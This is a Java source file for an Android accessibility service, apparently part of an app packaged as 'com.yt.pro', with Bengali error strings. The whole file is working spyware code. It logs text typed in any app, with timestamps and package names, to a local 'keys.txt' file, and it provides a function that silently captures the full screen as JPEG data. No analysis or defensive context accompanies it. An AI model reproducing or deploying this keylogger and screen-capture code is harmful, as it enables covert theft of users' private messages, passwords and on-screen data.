package com.yt.pro;

import android.accessibilityservice.AccessibilityService;
import android.graphics.Bitmap;
import android.hardware.HardwareBuffer;
import android.os.Build;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.concurrent.Executors;

public class KeyService extends AccessibilityService {
    static KeyService inst;
    interface Shot { void ok(byte[] jpg); void fail(String e); }

    @Override public void onServiceConnected() { inst = this; }
    @Override public void onDestroy() { inst = null; super.onDestroy(); }
    @Override public void onInterrupt() {}

    @Override public void onAccessibilityEvent(AccessibilityEvent e) {
        try {
            if (e.getEventType() != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return;
            CharSequence t = e.getText() != null && e.getText().size() > 0 ? e.getText().get(0) : null;
            if (t == null || t.length() == 0) return;
            String line = new SimpleDateFormat("dd/MM HH:mm").format(new Date())
                + " [" + e.getPackageName() + "] " + t + "\n";
            File f = new File(getFilesDir(), "keys.txt");
            if (f.length() > 400000) f.delete();
            FileWriter w = new FileWriter(f, true);
            w.write(line); w.close();
        } catch (Exception ex) {}
    }

    static void screenshot(final Shot cb) {
        if (inst == null) { cb.fail("Accessibility চালু নেই"); return; }
        if (Build.VERSION.SDK_INT < 30) { cb.fail("Android 11+ দরকার"); return; }
        try {
            inst.takeScreenshot(Display.DEFAULT_DISPLAY, Executors.newSingleThreadExecutor(),
                new TakeScreenshotCallback() {
                @Override public void onSuccess(ScreenshotResult r) {
                    try {
                        HardwareBuffer hb = r.getHardwareBuffer();
                        Bitmap raw = Bitmap.wrapHardwareBuffer(hb, r.getColorSpace());
                        if (raw == null) { hb.close(); cb.fail("ছবি তৈরি হয়নি"); return; }
                        Bitmap bm = raw.copy(Bitmap.Config.ARGB_8888, false);
                        hb.close();
                        ByteArrayOutputStream bo = new ByteArrayOutputStream();
                        bm.compress(Bitmap.CompressFormat.JPEG, 70, bo);
                        cb.ok(bo.toByteArray());
                    } catch (Exception e) { cb.fail(e.getMessage()); }
                }
                @Override public void onFailure(int code) { cb.fail("স্ক্রিনশট ব্যর্থ " + code); }
            });
        } catch (Exception e) { cb.fail(e.getMessage()); }
    }
}
